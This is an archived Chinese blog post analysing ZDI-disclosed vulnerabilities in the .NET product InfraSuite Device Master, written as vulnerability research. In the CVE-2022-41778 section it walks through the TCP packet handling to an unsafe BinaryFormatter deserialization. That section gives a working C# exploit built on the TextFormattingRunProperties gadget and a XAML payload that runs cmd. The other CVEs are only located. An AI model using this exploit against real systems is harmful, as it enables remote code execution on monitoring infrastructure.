---
title: 对ZDI公布的InfraSuite Device Master一揽子漏洞的分析 | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/infrasuite-device-master-cves
published_at: '2022-11-08'
archived_at: '2026-12-29'
category: 04-vuln-research
tags:
- CVE
- .NET
summary: 看到zdi发了一堆洞，有反序列化、目录穿越、权限绕过等等，还是dotnet的，于是有了此文。
license: 版权归原作者所有
content_hash: sha256:96f6393aaed78e28ad303839bc0c6b7e1ae9bb3b02ab7e860b8de6d70be6665c
---

> **原文标题**：对ZDI公布的InfraSuite Device Master一揽子漏洞的分析 | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/infrasuite-device-master-cves>
> **发布日期**：2022-11-08 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)

# 对ZDI公布的InfraSuite Device Master一揽子漏洞的分析

看到zdi发了一堆洞，有反序列化、目录穿越、权限绕过等等，还是dotnet的，于是有了此文。

Y4er2022年11月8日4 分钟阅读

[#CVE](/tags/CVE/)[#.NET](/tags/.NET/)

文章目录

[前言](#前言)[基础架构](#基础架构)[CVE-2022-41778](#cve-2022-41778)[构造payload](#构造payload)[CVE-2022-41657](#cve-2022-41657)[CVE-2022-41772](#cve-2022-41772)[CVE-2022-41688](#cve-2022-41688)[CVE-2022-40202](#cve-2022-40202)[总结](#总结)

看到zdi发了一堆洞，有反序列化、目录穿越、权限绕过等等，还是dotnet的，于是有了此文。

## 前言

ZDI爆的洞如图

![image.png](./images/01.webp)

## 基础架构

exe对应端口

```
C:\Program Files\InfraSuite Device Master\Device-DataCollect\Device-DataCollect.exe 3000
C:\Program Files\InfraSuite Device Master\Device-Gateway\Device-Gateway.exe  3100 3110
C:\Program Files\InfraSuite Device Master\Device-Gateway\Device-Gateway.exe 80 443
```

## CVE-2022-41778

<https://www.zerodayinitiative.com/advisories/ZDI-22-1478/>

这个漏洞在3100和3110端口

从TCP服务器到业务处理的逻辑如下

![image.png](./images/02.webp)

StartGatewayOperation中设置了网关服务的一些配置

![image.png](./images/03.webp)

初始化TCP端口

![image.png](./images/04.webp)

监听IPv4 v6，端口DEFAULT_TCP_PORT

![image.png](./images/05.png)

this.InitialWebEngine()中配置了web服务器

![image.png](./images/06.png)

在StartControlLayer中起worker线程跑业务逻辑

![image.png](./images/07.webp)

也就是MainLoop

![image.png](./images/08.webp)

在DoUpperLayerNWPacket中根据PacketData的sHeader字段的i32PayloadType进行switch case。

![image.png](./images/09.webp)

随便进入一个case

![image.png](./images/10.webp)

看到 `Serialization.DeSerializeBinary(sPacket.payload, out obj)`

![image.png](./images/11.webp)

直接binaryformatter，没啥好说的。关键点在于怎么构造payload。

## 构造payload

构造需要研究其tcp的处理逻辑，在ControlLayerMngt的构造函数中

![image.png](./images/12.webp)

初始化了一个TCPServerConnectionMngt，在ModuleInitialization中定义了TCP链接的send和receive事件。

![image.png](./images/13.webp)

我们发送给server的请求是receive事件，被ReceiveCallBack处理。

![image.png](./images/14.webp)

分别进行add、check操作

在add中将传入的buffer赋予自身this._gRxPacketBytesBuffer，变长存储字节数据。

![image.png](./images/15.webp)

check中检查数据包格式，重组PacketData对象

![image.png](./images/16.webp)

并调用this.AddRxPacket(packetData)将重组的packet对象加入this._gRxPacketList

![image.png](./images/17.webp)

回看MainLoop

![image.png](./images/18.webp)

this.CheckUpperLayerNWPacket();
this.DoUpperLayerNWPacket();

Check调用ReceivePacket判断this._gRxPacketList中是否有数据包

![image.png](./images/19.webp)

ReceivePacket调用GetFirstRxPacket拿到第一个数据包packet

![image.png](./images/20.webp)

然后调用this._gUpperLayerNWPacketQueue.AddToSyncQueue(packetData)将数据包加入到同步队列中。

DoUpperLayerNWPacket就是拿到队列中的第一个数据包

![image.png](./images/21.webp)

到这里的话就随便进入一个case，拿CtrlLayerNWCmd_FileOperation举例

![image.png](./images/22.webp)

将PacketData的payload字段反序列化回来，转为CtrlLayerNWCommand_FileOperation业务对象从而进行下一步业务处理。

那么到此，我们基本明白了其架构。

![image.png](./images/23.webp)

那么写EXP完全照搬就行了。

```csharp
using InfraSuiteManager.Common;
using System;
using System.IO;
using System.Runtime.Serialization;
using Microsoft.VisualStudio.Text.Formatting;
using System.Net.Sockets;

namespace ConsoleApp1
{
    internal class Program
    {
        [Serializable]
        public class TextFormattingRunPropertiesMarshal : ISerializable
        {
            protected TextFormattingRunPropertiesMarshal(SerializationInfo info, StreamingContext context)
            {
            }

            string _xaml;
            public void GetObjectData(SerializationInfo info, StreamingContext context)
            {
                Type typeTFRP = typeof(TextFormattingRunProperties);
                info.SetType(typeTFRP);
                info.AddValue("ForegroundBrush", _xaml);
            }
            public TextFormattingRunPropertiesMarshal(string xaml)
            {
                _xaml = xaml;
            }
        }
        static void Main(string[] args)
        {
            string xaml_payload = File.ReadAllText(@"1.txt");
            TextFormattingRunPropertiesMarshal payload = new TextFormattingRunPropertiesMarshal(xaml_payload);

            PacketData packet = new PacketData();
            PacketOperation packetOperation = new PacketOperation();
            if (!Serialization.SerializeBinary(payload, out packet.payload))
            {
                Console.WriteLine("serialize error.");
            }
            packet.sHeader.i32PayloadSize = packet.payload.Length;
            byte[] byTxPacket;
            packetOperation.MakePacketBytes(packet, out byTxPacket);

            TcpClient tcpClient = new TcpClient("172.16.9.136", 3000);
            NetworkStream stream = tcpClient.GetStream();
            var b = new BinaryWriter(stream);
            b.Write(byTxPacket);
            stream.Close();
            tcpClient.Close();

            Console.WriteLine("done.");
            Console.ReadKey();
        }
    }
}
```

```xml
<?xml version="1.0" encoding="utf-16"?>
<ObjectDataProvider MethodName="Start" IsInitialLoadEnabled="False" xmlns="http://schemas.microsoft.com/winfx/2006/xaml/presentation" xmlns:sd="clr-namespace:System.Diagnostics;assembly=System" xmlns:x="http://schemas.microsoft.com/winfx/2006/xaml">
  <ObjectDataProvider.ObjectInstance>
    <sd:Process>
      <sd:Process.StartInfo>
        <sd:ProcessStartInfo Arguments="/c notepad" StandardErrorEncoding="{x:Null}" StandardOutputEncoding="{x:Null}" UserName="" Password="{x:Null}" Domain="" LoadUserProfile="False" FileName="cmd" />
      </sd:Process.StartInfo>
    </sd:Process>
  </ObjectDataProvider.ObjectInstance>
</ObjectDataProvider>
```

![image.png](./images/24.webp)

对于Device-DataCollect 根据`packetData.sHeader.i32PayloadType`可以case到1

![image.png](./images/25.webp)

`InfraSuiteManager.DataCollectionLayer.DataCollectionLayerMngt.DCLNWCmd_DCServerStatus(ref PacketData)` 这个地方有反序列化

![image.png](./images/26.webp)

构造payload不写了，Device-DataCollect和Device-Gateway架构差不多。同样用PacketOperation构造packet数据包就行了。

其他的洞就是case不一样，以下就只写漏洞点所在了。

## CVE-2022-41657

InfraSuiteManager.ControlLayer.ControlLayerMngt.CtrlLayerNWCmd_FileOperation(ref PacketData)

![image.png](./images/27.webp)

fileName参数可控导致跨目录任意文件写入+任意文件删除

![image.png](./images/28.webp)

fileName参数导致任意文件读取

## CVE-2022-41772

没看出来，感觉是解压目录穿越

![image.png](./images/29.webp)

## CVE-2022-41688

![image.png](./images/30.webp)

## CVE-2022-40202

![image.png](./images/31.webp)

## 总结

很经典的dotnet tcp server的漏洞，尤其是server对于tcp packet的处理和业务逻辑的关联梳理，让我对dotnet的理解更进一步。

文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。

[← 上一篇**ZK框架权限绕过导致R1Soft RCE并接管Agent**](/posts/zk-framework-auth-bypass-case-r1soft-rce/)

[下一篇 →**滥用 Cloudflare ZeroTrust WARP 科学上网**](/posts/cloudflare-zerotrust-proxy/)

Continue reading

## 相关文章

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年3月17日3 分钟阅读

## [CVE-2023-27532 Veeam Backup & Replication leaked credentials](/posts/cve-2023-27532-veeam-backup-replication-leaked-credentials/)

创建ssl证书，并且绑定在BackupServerSslPort 9401端口上。

[#CVE](/tags/CVE/)[#.NET](/tags/.NET/)

[→](/posts/cve-2023-27532-veeam-backup-replication-leaked-credentials/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2022年3月22日1 分钟阅读

## [CVE-2022-26503 Veeam Agent for Microsoft Windows LPE](/posts/cve-2022-26503-veeam-agent-for-microsoft-windows-lpe/)

用CBinaryServerFormatterSink新的反序列化类替换TypeFilterLevel.Full。

[#CVE](/tags/CVE/)[#.NET](/tags/.NET/)[#LPE](/tags/LPE/)

[→](/posts/cve-2022-26503-veeam-agent-for-microsoft-windows-lpe/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2022年3月17日8 分钟阅读

## [CVE-2022-26500 Veeam Backup & Replication RCE](/posts/cve-2022-26500-veeam-backup-replication-rce/)

还有补丁包VeeamBackup&Replication11.0.1.126120220302.zip的下载地址。

[#CVE](/tags/CVE/)[#RCE](/tags/RCE/)[#.NET](/tags/.NET/)

[→](/posts/cve-2022-26500-veeam-backup-replication-rce/)
